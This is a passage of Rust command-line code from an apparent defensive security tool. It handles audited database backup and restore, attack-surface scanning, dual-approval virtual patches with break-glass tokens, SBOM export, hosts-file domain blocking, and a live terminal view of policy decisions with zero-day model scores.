            engine.storage().append_audit(
                "cli",
                "storage.backup",
                Some(&path.display().to_string()),
                "success",
                Some(&format!("destination={}", path.display())),
            )?;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({ "backup": path }))?
                );
            } else {
                println!("database backup written to {}", path.display());
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Restore { .. } => {
            unreachable!("restore is handled before the engine is opened")
        }
        ZeroDayCommand::Score { .. } => {
            unreachable!("score is handled before the engine is opened")
        }
    }
}

fn read_key_bytes(path: Option<&Path>) -> Result<Option<Vec<u8>>, Box<dyn std::error::Error>> {
    let Some(path) = path else {
        return Ok(None);
    };
    let bytes = std::fs::read(path)?;
    if bytes.is_empty() {
        return Err(boxed_error(format!("key file {} is empty", path.display())));
    }
    Ok(Some(bytes))
}

fn approval_passphrase_from_env() -> Result<Option<String>, Box<dyn std::error::Error>> {
    match std::env::var("SECURITAI_APPROVAL_PASSPHRASE") {
        Ok(value) => {
            let trimmed = value.trim_end_matches(['\r', '\n']);
            if trimmed.is_empty() {
                Err(boxed_error(
                    "SECURITAI_APPROVAL_PASSPHRASE is set but empty; unset it or provide the passphrase",
                ))
            } else {
                Ok(Some(trimmed.to_string()))
            }
        }
        Err(std::env::VarError::NotPresent) => Ok(None),
        Err(error) => Err(boxed_error(format!(
            "cannot read SECURITAI_APPROVAL_PASSPHRASE: {error}"
        ))),
    }
}

fn restore_database_from_backup(
    input: &Path,
    to: &Path,
    confirm: bool,
) -> Result<String, Box<dyn std::error::Error>> {
    if !confirm {
        return Err(boxed_error(
            "restore needs --confirm; it creates the destination database from the backup",
        ));
    }
    if !input.is_file() {
        return Err(boxed_error(format!(
            "backup file '{}' does not exist",
            input.display()
        )));
    }
    if to == input {
        return Err(boxed_error(
            "restore destination must differ from the backup file",
        ));
    }
    if to.exists() {
        return Err(boxed_error(format!(
            "restore destination '{}' already exists; choose a new path",
            to.display()
        )));
    }
    let file_name = to
        .file_name()
        .and_then(|name| name.to_str())
        .ok_or_else(|| boxed_error("restore destination needs a file name"))?;
    let temp = to.with_file_name(format!(".{file_name}.restore-{}.tmp", std::process::id()));
    std::fs::copy(input, &temp)?;
    let result = (|| -> Result<String, Box<dyn std::error::Error>> {
        let storage = securitai_storage::Storage::open(&temp)?;
        let integrity = storage.integrity_check()?;
        if !integrity.eq_ignore_ascii_case("ok") {
            return Err(boxed_error(format!(
                "backup integrity check failed: {integrity}"
            )));
        }
        let schema = storage.schema_version()?;
        let audit = storage.verify_audit_chain()?;
        if !audit.valid {
            return Err(boxed_error(format!(
                "backup audit chain is invalid (broken at {}); refusing to restore",
                audit.broken_at.unwrap_or_else(|| "unknown".to_string())
            )));
        }
        let restored_to = storage.backup(to)?;
        storage.append_audit(
            "cli",
            "storage.restore",
            Some(&restored_to.display().to_string()),
            "success",
            Some(&format!(
                "source={}; destination={}; schema_version={schema}",
                input.display(),
                restored_to.display()
            )),
        )?;
        let restored = securitai_storage::Storage::open(&restored_to)?;
        let restored_integrity = restored.integrity_check()?;
        let restored_schema = restored.schema_version()?;
        let restored_audit = restored.verify_audit_chain()?;
        if !restored_audit.valid {
            return Err(boxed_error(
                "restored database audit chain verification failed; remove the destination and inspect the backup",
            ));
        }
        Ok(format!(
            "backup restored to {} (integrity {restored_integrity}, schema v{restored_schema}, audit chain verified with {} entries)",
            restored_to.display(),
            restored_audit.entries
        ))
    })();
    let _ = std::fs::remove_file(&temp);
    result
}

fn handle_surface(
    db: Option<&Path>,
    command: Option<SurfaceCommand>,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    let command = command.unwrap_or(SurfaceCommand::Scan {
        paths: Vec::new(),
        limit: 500,
    });
    match command {
        SurfaceCommand::Scan { paths, limit } => {
            let roots = if paths.is_empty() {
                securitai_runtime::surface::default_roots()
            } else {
                paths
            };
            if roots.is_empty() {
                return Err(boxed_error(
                    "no folders to scan; pass --path <DIR> (the default user folders do not exist)",
                ));
            }
            let report = securitai_runtime::surface::scan(&roots, limit);
            if let Ok(engine) = open_engine(db) {
                let _ = engine.storage().append_audit(
                    "cli",
                    "surface.scan",
                    None,
                    "success",
                    Some(&format!(
                        "files={}; findings={}; truncated={}",
                        report.files_scanned,
                        report.findings.len(),
                        report.truncated
                    )),
                );
            }
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
                return Ok(EXIT_OK);
            }
            println!(
                "attack surface scan  {}",
                time::format_rfc3339_millis(report.scanned_at)
            );
            println!("folders        {}", report.roots.join(", "));
            println!(
                "files scanned  {}{}",
                report.files_scanned,
                if report.truncated {
                    " (stopped early: limit reached)"
                } else {
                    ""
                }
            );
            if report.counts.is_empty() {
                println!("categories     none of the tracked high-risk types found");
            } else {
                println!("categories");
                for (category, count) in &report.counts {
                    println!("  {category:<16} {count}");
                }
            }
            if !report.findings.is_empty() {
                println!("\nfindings ({} shown)", report.findings.len());
                for finding in &report.findings {
                    println!(
                        "  {:<15} {:>9}  {}",
                        finding.category, finding.size_bytes, finding.path
                    );
                }
            }
            println!("\nrecommendations");
            for item in &report.recommendations {
                println!("  - {item}");
            }
            Ok(EXIT_OK)
        }
    }
}

fn parse_patch_rule(rule: &Path) -> Result<Rule, Box<dyn std::error::Error>> {
    let raw = std::fs::read_to_string(rule)?;
    match serde_json::from_str::<Rule>(&raw) {
        Ok(rule) => Ok(rule),
        Err(_) => {
            let rules = load_rules(&raw)?;
            if rules.len() != 1 {
                return Err(boxed_error(
                    "a virtual patch file must contain exactly one rule",
                ));
            }
            Ok(rules
                .into_iter()
                .next()
                .expect("the rule count was checked"))
        }
    }
}

fn handle_patch(
    db: Option<&Path>,
    command: PatchCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    let engine = open_engine(db)?;
    match command {
        PatchCommand::Add {
            rule,
            ttl_hours,
            by,
            second,
        } => {
            let single = parse_patch_rule(&rule)?;
            let patch = match (by.as_deref(), second.as_deref()) {
                (Some(first), Some(second)) => {
                    let passphrase = approval_passphrase_from_env()?;
                    engine.install_virtual_patch_with_approval_and_passphrase(
                        single,
                        ttl_hours,
                        first,
                        second,
                        passphrase.as_deref(),
                    )?
                }
                (None, None) => engine.install_virtual_patch(single, ttl_hours)?,
                _ => {
                    return Err(boxed_error(
                        "--by and --second must be provided together for dual-control approval",
                    ))
                }
            };
            if json {
                println!("{}", serde_json::to_string_pretty(&patch)?);
            } else {
                println!("virtual patch installed");
                println!("  rule     {}", patch.rule_id);
                println!("  name     {}", patch.name);
                println!(
                    "  expires  {} ({} hour(s))",
                    time::format_rfc3339_millis(patch.expires_at),
                    ttl_hours
                );
                if by.is_some() {
                    println!("  approval two local accounts");
                }
            }
            Ok(EXIT_OK)
        }
        PatchCommand::Lab { rule, events } => {
            let single = parse_patch_rule(&rule)?;
            let preview = engine.preview_virtual_patch(&single, events)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&preview)?);
                return Ok(EXIT_OK);
            }
            println!("virtual patch shadow lab (nothing installed)");
            println!(
                "  rule          {} ({})",
                preview.rule_id, preview.rule_name
            );
            println!("  {}", preview.summary);
            if !preview.warnings.is_empty() {
                println!("warnings");
                for warning in &preview.warnings {
                    println!("  - {warning}");
                }
            }
            if !preview.samples.is_empty() {
                println!("newly restricted samples");
                for sample in &preview.samples {
                    println!(
                        "  {:<18} {} -> {}  risk {:.1}  {}",
                        sample.event_type,
                        sample.baseline_decision.as_str(),
                        sample.candidate_decision.as_str(),
                        sample.risk_score,
                        sample.summary
                    );
                }
            }
            Ok(EXIT_OK)
        }
        PatchCommand::List => {
            let patches = engine.list_virtual_patches()?;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(
                        &serde_json::json!({ "virtual_patches": patches })
                    )?
                );
            } else if patches.is_empty() {
                println!("no virtual patches installed");
            } else {
                for patch in &patches {
                    println!(
                        "{}  expires {}  {:<8}  {}",
                        patch.rule_id,
                        time::format_rfc3339_millis(patch.expires_at),
                        if patch.enabled { "enabled" } else { "disabled" },
                        patch.name
                    );
                }
            }
            Ok(EXIT_OK)
        }
        PatchCommand::Remove { id } => {
            engine.remove_virtual_patch(&id)?;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({ "removed": id }))?
                );
            } else {
                println!("virtual patch '{id}' removed");
            }
            Ok(EXIT_OK)
        }
        PatchCommand::Renew {
            id,
            ttl_hours,
            by,
            second,
        } => {
            let passphrase = approval_passphrase_from_env()?;
            let patch = engine.renew_virtual_patch_with_approval_and_passphrase(
                &id,
                ttl_hours,
                &by,
                &second,
                passphrase.as_deref(),
            )?;
            if json {
                println!("{}", serde_json::to_string_pretty(&patch)?);
            } else {
                println!(
                    "virtual patch '{}' renewed until {} ({} hour(s))",
                    patch.rule_id,
                    time::format_rfc3339_millis(patch.expires_at),
                    ttl_hours
                );
                println!("  approval two local accounts (+ passphrase factor when configured)");
            }
            Ok(EXIT_OK)
        }
        PatchCommand::BreakGlassIssue {
            id,
            operator,
            reason,
            ttl_minutes,
        } => {
            let grant = engine.issue_break_glass_token(&id, &operator, &reason, ttl_minutes)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&grant)?);
            } else {
                println!("break-glass token issued (shown once, only its hash is stored)");
                println!("  token_id {}", grant.token_id);
                println!("  token    {}", grant.token);
                println!("  patch    {}", grant.patch_id);
                println!("  operator {}", grant.operator);
                println!(
                    "  expires  {}",
                    time::format_rfc3339_millis(grant.expires_at)
                );
                println!(
                    "  use with: patch break-glass-remove {} --operator {} --reason <reason> --token <token>",
                    grant.patch_id, grant.operator
                );
            }
            Ok(EXIT_OK)
        }
        PatchCommand::BreakGlassRemove {
            id,
            operator,
            reason,
            token,
        } => {
            let token = match token {
                Some(token) if !token.trim().is_empty() => token,
                _ => {
                    return Err(boxed_error(
                        "break-glass removal needs --token or SECURITAI_BREAK_GLASS_TOKEN (issue one with `patch break-glass-issue`)",
                    ))
                }
            };
            let record = engine
                .break_glass_remove_virtual_patch_with_token(&id, &operator, &reason, &token)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&record)?);
            } else {
                println!("virtual patch '{id}' removed through break-glass (audited)");
                println!(
                    "  token {} is now {}; post-review is required",
                    record.token_id, record.review_status
                );
            }
            Ok(EXIT_OK)
        }
        PatchCommand::BreakGlassList { limit } => {
            let tokens = engine.list_break_glass_tokens(limit)?;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({ "tokens": tokens }))?
                );
            } else if tokens.is_empty() {
                println!("no break-glass tokens recorded");
            } else {
                for token in &tokens {
                    println!(
                        "{}  {:<8}  patch={}  operator={}  expires {}",
                        token.token_id,
                        token.review_status,
                        token.patch_id,
                        token.operator,
                        time::format_rfc3339_millis(token.expires_at)
                    );
                    if token.used_at.is_some() {
                        println!(
                            "  used_at {}  reason: {}",
                            token.used_at.unwrap_or(0),
                            token.used_reason.as_deref().unwrap_or("")
                        );
                    }
                }
            }
            Ok(EXIT_OK)
        }
        PatchCommand::BreakGlassReview {
            token_id,
            reviewer,
            note,
        } => {
            let record = engine.review_break_glass_token(&token_id, &reviewer, &note)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&record)?);
            } else {
                println!(
                    "break-glass token {} reviewed by {} ({})",
                    record.token_id, reviewer, record.review_status
                );
            }
            Ok(EXIT_OK)
        }
        PatchCommand::Expire => {
            let expired = engine.expire_virtual_patches()?;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({ "expired": expired }))?
                );
            } else if expired.is_empty() {
                println!("no expired virtual patches");
            } else {
                println!(
                    "removed {} expired virtual patch rule(s): {}",
                    expired.len(),
                    expired.join(", ")
                );
            }
            Ok(EXIT_OK)
        }
    }
}

fn handle_sbom(out: Option<&Path>, json: bool) -> Result<u8, Box<dyn std::error::Error>> {
    let document = securitai_runtime::sbom::cyclonedx(
        securitai_runtime::sbom::EMBEDDED_CARGO_LOCK,
        securitai_runtime::VERSION,
    );
    let components = document["components"].as_array().map(Vec::len).unwrap_or(0);
    let pretty = serde_json::to_string_pretty(&document)?;
    match out {
        Some(path) => {
            if let Some(parent) = path.parent() {
                if !parent.as_os_str().is_empty() {
                    std::fs::create_dir_all(parent)?;
                }
            }
            std::fs::write(path, format!("{pretty}\n"))?;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "path": path.display().to_string(),
                        "components": components
                    }))?
                );
            } else {
                println!("wrote {components} components to {}", path.display());
            }
        }
        None => println!("{pretty}"),
    }
    Ok(EXIT_OK)
}

fn handle_privileged(
    db: Option<&Path>,
    command: PrivilegedCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        PrivilegedCommand::Status => {
            let status = privilege_status();
            if json {
                println!("{}", serde_json::to_string_pretty(&status)?);
            } else {
                println!("privileged controls");
                println!("  elevated   {}", status.elevated);
                println!("  platform   {}", status.platform);
                println!("  note       {}", status.note);
                for control in &status.controls {
                    println!(
                        "  {:<24} {:<14} {}",
                        control.id,
                        if control.available {
                            "available"
                        } else {
                            "unavailable"
                        },
                        control.requirement
                    );
                }
            }
            Ok(EXIT_OK)
        }
        PrivilegedCommand::HostsBlock {
            domains,
            hosts_file,
            dry_run,
        } => {
            if domains.is_empty() {
                return Err(boxed_error("give at least one domain to block"));
            }
            let hosts = hosts_file.unwrap_or_else(default_hosts_path);
            let existing = read_hosts_text(&hosts)?;
            if dry_run {
                let rendered =
                    render_hosts_with_blocks(&existing, &domains).map_err(boxed_error)?;
                if json {
                    println!(
                        "{}",
                        serde_json::to_string_pretty(&serde_json::json!({
                            "hosts_file": hosts.display().to_string(),
                            "dry_run": true,
                            "domains": domains,
                            "content": rendered
                        }))?
                    );
                } else {
                    println!("dry run: {} would become:\n{}", hosts.display(), rendered);
                }
                return Ok(EXIT_OK);
            }
            let rendered = apply_hosts_block(&hosts, &domains).map_err(boxed_error)?;
            if let Ok(engine) = open_engine(db) {
                let _ = engine.storage().append_audit(
                    "cli",
                    "privileged.hosts_block",
                    None,
                    "success",
                    Some(&format!(
                        "hosts={}; domains={}",
                        hosts.display(),
                        domains.join(",")
                    )),
                );
            }
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "hosts_file": hosts.display().to_string(),
                        "elevated": is_elevated(),
                        "domains": domains,
                        "content": rendered
                    }))?
                );
            } else {
                println!("blocked {} domain(s) in {}", domains.len(), hosts.display());
            }
            Ok(EXIT_OK)
        }
        PrivilegedCommand::HostsUnblock {
            hosts_file,
            dry_run,
        } => {
            let hosts = hosts_file.unwrap_or_else(default_hosts_path);
            let existing = read_hosts_text(&hosts)?;
            if dry_run {
                let rendered = render_hosts_with_blocks(&existing, &[]).map_err(boxed_error)?;
                if json {
                    println!(
                        "{}",
                        serde_json::to_string_pretty(&serde_json::json!({
                            "hosts_file": hosts.display().to_string(),
                            "dry_run": true,
                            "content": rendered
                        }))?
                    );
                } else {
                    println!("dry run: {} would become:\n{}", hosts.display(), rendered);
                }
                return Ok(EXIT_OK);
            }
            let rendered = remove_hosts_block(&hosts).map_err(boxed_error)?;
            if let Ok(engine) = open_engine(db) {
                let _ = engine.storage().append_audit(
                    "cli",
                    "privileged.hosts_unblock",
                    None,
                    "success",
                    Some(&format!("hosts={}", hosts.display())),
                );
            }
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "hosts_file": hosts.display().to_string(),
                        "elevated": is_elevated(),
                        "content": rendered
                    }))?
                );
            } else {
                println!("removed the securitai block from {}", hosts.display());
            }
            Ok(EXIT_OK)
        }
    }
}

fn default_hosts_path() -> std::path::PathBuf {
    if cfg!(windows) {
        let root = std::env::var_os("SystemRoot")
            .map(std::path::PathBuf::from)
            .unwrap_or_else(|| std::path::PathBuf::from("C:\\Windows"));
        root.join("System32")
            .join("drivers")
            .join("etc")
            .join("hosts")
    } else {
        std::path::PathBuf::from("/etc/hosts")
    }
}

fn read_hosts_text(hosts: &Path) -> Result<String, Box<dyn std::error::Error>> {
    match std::fs::read_to_string(hosts) {
        Ok(text) => Ok(text),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(String::new()),
        Err(error) => Err(boxed_error(format!(
            "cannot read {}: {error}",
            hosts.display()
        ))),
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ResolvedTailFormat {
    Compact,
    Narrow,
    Card,
    Full,
    Htop,
}

impl ResolvedTailFormat {
    fn for_requested(requested: TailFormat, tty: bool, width: usize) -> Self {
        match requested {
            TailFormat::Auto if tty && width >= 80 => Self::Htop,
            TailFormat::Auto if tty => Self::Narrow,
            TailFormat::Auto => Self::Compact,
            TailFormat::Compact => Self::Compact,
            TailFormat::Narrow => Self::Narrow,
            TailFormat::Card => Self::Card,
            TailFormat::Full => Self::Full,
            TailFormat::Htop => Self::Htop,
        }
    }

    fn label(self) -> &'static str {
        match self {
            Self::Compact => "compact",
            Self::Narrow => "narrow",
            Self::Card => "card",
            Self::Full => "full",
            Self::Htop => "htop",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TailVisibility {
    All,
    Quiet,
    AlertsOnly,
}

struct TailRender {
    format: ResolvedTailFormat,
    color: bool,
    width: usize,
    tty: bool,
    visibility: TailVisibility,
}

impl TailRender {
    fn resolve(requested: TailFormat, color_mode: ColorMode, visibility: TailVisibility) -> Self {
        let tty = std::io::stdout().is_terminal();
        let width = terminal_width();
        let color = match color_mode {
            ColorMode::Always => true,
            ColorMode::Never => false,
            ColorMode::Auto => tty && std::env::var_os("NO_COLOR").is_none(),
        };
        Self {
            format: ResolvedTailFormat::for_requested(requested, tty, width),
            color,
            width,
            tty,
            visibility,
        }
    }

    fn visible(&self, decision: PolicyDecision) -> bool {
        match self.visibility {
            TailVisibility::All => true,
            TailVisibility::Quiet => decision != PolicyDecision::Allow,
            TailVisibility::AlertsOnly => decision == PolicyDecision::Block,
        }
    }

    fn show_status(&self) -> bool {
        self.tty
            && !matches!(
                self.format,
                ResolvedTailFormat::Compact | ResolvedTailFormat::Htop
            )
    }
}

struct TailScreenEntry {
    event_id: String,
    decided_at: i64,
    decision: PolicyDecision,
    risk_score: f32,
    protocol: String,
    event_type: String,
    summary: String,
    applies: bool,
    score: Option<securitai_ai::ZeroDayScore>,
}

struct TailScreenState {
    analyzer: Option<securitai_ai::ZeroDayAnalyzer>,
    model_error: Option<String>,
    entries: std::collections::VecDeque<TailScreenEntry>,
    capacity: usize,
}

impl TailScreenState {
    fn new(capacity: usize) -> Self {
        let (analyzer, model_error) = match securitai_ai::ZeroDayAnalyzer::from_embedded() {
            Ok(analyzer) => (Some(analyzer), None),
            Err(error) => (None, Some(error.to_string())),
        };
        Self {
            analyzer,
            model_error,
            entries: std::collections::VecDeque::new(),
            capacity: capacity.clamp(12, 200),
        }
    }

    fn record_batch(
        &mut self,
        storage: &securitai_storage::Storage,
        rows: &[RecentDecision],
    ) -> Result<(), securitai_storage::StorageError> {
        for row in rows {
            let (applies, score) = match &self.analyzer {
                Some(analyzer) => match storage.event_by_id(&row.event_id)? {
                    Some(event) => (
                        securitai_ai::zeroday::applies_to(&event),
                        Some(analyzer.score_details(&event)),
                    ),
                    None => (false, None),
                },
                None => (false, None),
            };
            self.entries.push_back(TailScreenEntry {
                event_id: row.event_id.clone(),
                decided_at: row.decided_at,
                decision: row.decision,
                risk_score: row.risk_score,
                protocol: row.protocol.clone(),
                event_type: row.event_type.clone(),
                summary: row.summary.clone(),
                applies,
                score,
            });
            while self.entries.len() > self.capacity {
                self.entries.pop_front();
            }
        }
        Ok(())
    }
}

struct TailScreenGuard;

impl TailScreenGuard {
    fn enter() -> Self {
        print!("\x1b[?1049h\x1b[?25l\x1b[2J\x1b[H");
        let _ = std::io::stdout().flush();
        Self
    }

    fn draw(lines: &[String]) {
        print!("\x1b[H\x1b[2J");
        for line in lines {
            println!("{line}");
        }
        let _ = std::io::stdout().flush();
    }
}

impl Drop for TailScreenGuard {
    fn drop(&mut self) {
        print!("\x1b[?25h\x1b[?1049l");
        let _ = std::io::stdout().flush();
    }
}

fn draw_tail_screen(lines: &[String], tty: bool) {
    if tty {
        TailScreenGuard::draw(lines);
    } else {
        println!("{}", lines.join("\n"));
        println!();
    }
}

fn strip_ansi(text: &str) -> String {
    let mut output = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(ch) = chars.next() {
        if ch == '\x1b' && chars.peek() == Some(&'[') {
            chars.next();
            for next in chars.by_ref() {
                if next.is_ascii_alphabetic() {
                    break;
                }
            }
        } else {
            output.push(ch);
        }
    }
    output
}

fn screen_visible_len(text: &str) -> usize {
    strip_ansi(text).chars().count()
}

fn screen_line(text: &str, width: usize) -> String {
    let truncated = truncate_chars(text, width);
    let padding = width.saturating_sub(truncated.chars().count());
    format!("{truncated}{}", " ".repeat(padding))
}

fn screen_pad(text: &str, width: usize) -> String {
    let visible = screen_visible_len(text);
    if visible > width {
        let plain = strip_ansi(text);
        let truncated = truncate_chars(&plain, width);
        let padding = width.saturating_sub(truncated.chars().count());
        return format!("{truncated}{}", " ".repeat(padding));
    }
    format!("{text}{}", " ".repeat(width - visible))
}

fn screen_rule(title: &str, width: usize) -> String {
    let title = truncate_chars(title, width.saturating_sub(2));
    let mut line = format!("─{title}");
    let used = line.chars().count();
    if used < width {
        line.push_str(&"─".repeat(width - used));
    }
    line
}

fn screen_header(text: &str, width: usize, color: bool) -> String {
    let line = screen_line(text, width);
    if color {
        format!("\x1b[1;97;44m{line}\x1b[0m")
    } else {
        line
    }
}

fn screen_percent(value: f64) -> String {
    format!("{:.2}%", value.clamp(0.0, 1.0) * 100.0)
}

fn screen_bar(value: f64, width: usize) -> String {
    let width = width.max(1);
    let filled = ((value.clamp(0.0, 1.0) * width as f64).round() as usize).min(width);
    format!("{}{}", "█".repeat(filled), "░".repeat(width - filled))
}

fn render_tail_screen(
    state: &TailScreenState,
    session: &TailSession,
    cursor: Option<DecisionCursor>,
    render: &TailRender,
    interval: Duration,
    elapsed: Duration,
    filter_label: &str,
    checkpoint: Option<&Path>,
) -> Vec<String> {
    let width = render.width.max(60);
    let mut lines = Vec::new();
    let now = time::now_millis();
    let title = format!(" SECURITAI TAIL [htop]  {}  ·  live ", wall_clock(now));
    lines.push(screen_header(&title, width, render.color));
    let model_line = match &state.analyzer {
        Some(analyzer) => format!(
            " model ai-zeroday {}  thr {:.6}  poll {}ms",
            analyzer.model_version(),
            analyzer.threshold(),
            interval.as_millis()
        ),
        None => format!(
            " model ai-zeroday unavailable  poll {}ms",
            interval.as_millis()
        ),
    };
    lines.push(screen_line(&model_line, width));
    let lag = cursor
        .map(|cursor| format!("{}ms", now.saturating_sub(cursor.decided_at)))
        .unwrap_or_else(|| "-".to_string());
    lines.push(screen_line(
        &format!(" {}  lag {lag}", session.summary(elapsed)),
        width,
    ));
    if let Some(path) = checkpoint {
        lines.push(screen_line(
            &format!(" checkpoint {}", path.display()),
            width,
        ));
    }
    lines.push("─".repeat(width));

    let inner = width.saturating_sub(1);
    let left_width = (inner * 42 / 100)
        .clamp(24, 46)
        .min(inner.saturating_sub(12));
    let right_width = inner.saturating_sub(left_width);
    let visible_total = state
        .entries
        .iter()
        .filter(|entry| render.visible(entry.decision))
        .count();
    let visible_entries: Vec<&TailScreenEntry> = state
        .entries
        .iter()
        .rev()
        .filter(|entry| render.visible(entry.decision))
        .take(6)
        .collect();

    let mut left_lines: Vec<String> = Vec::new();
    if visible_entries.is_empty() {
        left_lines.push(" waiting for decisions...".to_string());
    } else {
        for entry in &visible_entries {
            let token_plain = format!("{:<11}", decision_token(entry.decision));
            let token = paint_decision(entry.decision, &token_plain, render.color);
            let meta = format!(
                "{}  {}  {:<4}  {:>3.0}",
                wall_clock(entry.decided_at),
                token,
                truncate_chars(&entry.protocol, 4),
                entry.risk_score
            );
            left_lines.push(screen_pad(&meta, left_width));
            let detail = narrative_parts(&entry.event_type, entry.decision, &entry.summary);
            left_lines.push(screen_line(&format!("   {detail}"), left_width));
        }
    }

    let latest = state
        .entries
        .iter()
        .rev()
        .find(|entry| render.visible(entry.decision));
    let mut right_lines: Vec<String> = Vec::new();
    if let Some(entry) = latest {
        right_lines.push(screen_line(
            &format!(
                " event    {} · {} · {}",
                entry.event_type,
                short_id(&entry.event_id),
                wall_clock(entry.decided_at)
            ),
            right_width,
        ));
        right_lines.push(screen_line(
            &format!(
                " decision {} · risk {:.0} · {}",
                decision_token(entry.decision),
                entry.risk_score,
                entry.protocol
            ),
            right_width,
        ));
        if let Some(score) = &entry.score {
            let threshold = state
                .analyzer
                .as_ref()
                .map(|analyzer| analyzer.threshold())
                .unwrap_or(0.0);
            let margin = score.attack_probability - threshold;
            let positive = entry.applies && score.attack_probability >= threshold;
            let verdict = if !entry.applies {
                "OUT OF SCOPE"
            } else if positive {
                "POSITIVE"
            } else {
                "ABSTAIN"
            };
            let verdict_line = screen_line(
                &format!(" verdict  {verdict} · margin {margin:+.6}"),
                right_width,
            );
            if render.color {
                let style = if !entry.applies {
                    "\x1b[2;37m"
                } else if positive {
                    "\x1b[1;31m"
                } else {
                    "\x1b[1;33m"
                };
                right_lines.push(format!("{style}{verdict_line}\x1b[0m"));
            } else {
                right_lines.push(verdict_line);
            }
            right_lines.push(screen_line(
                &format!(
                    " attack   {} · stage {}",
                    screen_percent(score.attack_probability),
                    score.stage
                ),
                right_width,
            ));
            right_lines.push(screen_line(
                &format!(
                    " source   {} p={} · thr {:.6}",
                    score.stage_source,
                    screen_percent(score.stage_source_probability),
                    threshold
                ),
                right_width,
            ));
            right_lines.push(screen_line(
                &format!(
                    " sparse   {} · {} matched n-grams",
                    screen_percent(score.sparse_attack_probability),
                    score.matched_features
                ),
                right_width,
            ));
            right_lines.push(screen_line(
                &format!(
                    " dense    {} · {} document bytes",
                    screen_percent(score.dense_attack_probability),
                    score.document_bytes
                ),
                right_width,
            ));
            right_lines.push(screen_line(" stages (ensemble)", right_width));
            let bar_width = right_width.saturating_sub(24).clamp(6, 26);
            for (stage, probability) in &score.stage_probabilities {
                let marker = if stage == &score.stage { "▶" } else { " " };
                let bar = screen_bar(*probability, bar_width);
                let bar = if render.color {
                    if stage == &score.stage {
                        format!("\x1b[33m{bar}\x1b[0m")
                    } else {
                        format!("\x1b[32m{bar}\x1b[0m")
                    }
                } else {
                    bar
                };
                let line = format!(
                    " {marker} {:<12} {bar} {:>7}",
                    truncate_chars(stage, 12),
                    screen_percent(*probability)
                );
                right_lines.push(screen_pad(&line, right_width));
            }
        } else if let Some(error) = &state.model_error {
            right_lines.push(screen_line(
                &format!(" zero-day score unavailable: {error}"),
                right_width,
            ));
        } else {
            right_lines.push(screen_line(
                " zero-day score unavailable: event not found",
                right_width,
            ));
        }
    } else {
        right_lines.push(" waiting for events...".to_string());
    }

    let left_rule = screen_rule(&format!(" RECENT DECISIONS ({visible_total}) "), left_width);
    let right_rule = screen_rule(" ZERO-DAY SCORE (latest) ", right_width);
    let section = format!("{left_rule}┼{right_rule}");
    lines.push(if render.color {
        format!("\x1b[1;36m{section}\x1b[0m")
    } else {
        section
    });
    let row_count = left_lines.len().max(right_lines.len());
    for index in 0..row_count {
        let left = left_lines.get(index).cloned().unwrap_or_default();
        let right = right_lines.get(index).cloned().unwrap_or_default();
        lines.push(format!(
            "{}│{}",
            screen_pad(&left, left_width),
            screen_pad(&right, right_width)
        ));
    }
    lines.push("─".repeat(width));
    let mode = match render.visibility {
        TailVisibility::All => String::new(),
        TailVisibility::Quiet => " · mode quiet".to_string(),
        TailVisibility::AlertsOnly => " · mode alerts-only".to_string(),
    };
    lines.push(screen_line(
        &format!(
            " Ctrl-C stop · refresh {}ms{mode} · filter {filter_label}",
            interval.as_millis()
        ),
        width,
    ));
    lines
}

fn print_wrapped(text: &str, width: usize) {
    for line in wrap_text(text, width) {
        println!("{line}");
    }
}

fn short_reason(reason: &str) -> String {
    reason
        .replace(" is above the block threshold ", " > block ")
        .replace(" above the block threshold ", " > block ")
        .replace(" at or below the allow threshold ", " ≤ allow ")
        .replace(" with sufficient confidence ", " · confidence ")
        .replace(" is below ", " < ")
}

fn print_tail_field(label: &str, value: &str, width: usize) {
    let prefix = format!("  {label:<9}");
    let indent = " ".repeat(prefix.chars().count());
    let available = width.saturating_sub(prefix.chars().count()).max(8);
    for (index, line) in wrap_text(value, available).iter().enumerate() {
        if index == 0 {
            println!("{prefix}{line}");
        } else {
            println!("{indent}{line}");
        }
    }
}

fn terminal_width() -> usize {
    std::env::var("COLUMNS")
        .ok()
        .and_then(|value| value.parse::<usize>().ok())
        .filter(|width| *width >= 40)
        .unwrap_or(100)
}

fn print_tail_divider(millis: i64, width: usize) {
    print_wrapped(&format!("── {} ──", tail_clock(millis)), width);
}

fn print_tail_group(group: &[RecentDecision], render: &TailRender) -> bool {
    let Some(first) = group.first() else {
        return false;
    };
    if !render.visible(first.decision) {
        return false;
    }
    match render.format {
        ResolvedTailFormat::Compact => print_tail_compact(group, render),
        ResolvedTailFormat::Narrow => print_tail_narrow(group, render),
        ResolvedTailFormat::Card => print_tail_card(group, render, false),
        ResolvedTailFormat::Full => print_tail_card(group, render, true),
        ResolvedTailFormat::Htop => return false,
    };
    true
}

fn print_tail_narrow(group: &[RecentDecision], render: &TailRender) {
    let Some(row) = group.first() else {
        return;
    };
    let count = group.len();
    let last_at = group
        .last()
        .map(|row| row.decided_at)
        .unwrap_or(row.decided_at);
    let decision = decision_token(row.decision);
    let decision = if count > 1 {
        format!("{decision} ×{count}")
    } else {
        decision
    };
    let (band, _) = risk_band(row.risk_score);
    let risk = format!("{band:<5} {:>3.0}", row.risk_score);
    let protocol = format!("{:<5}", row.protocol);
    let first_line = format!(
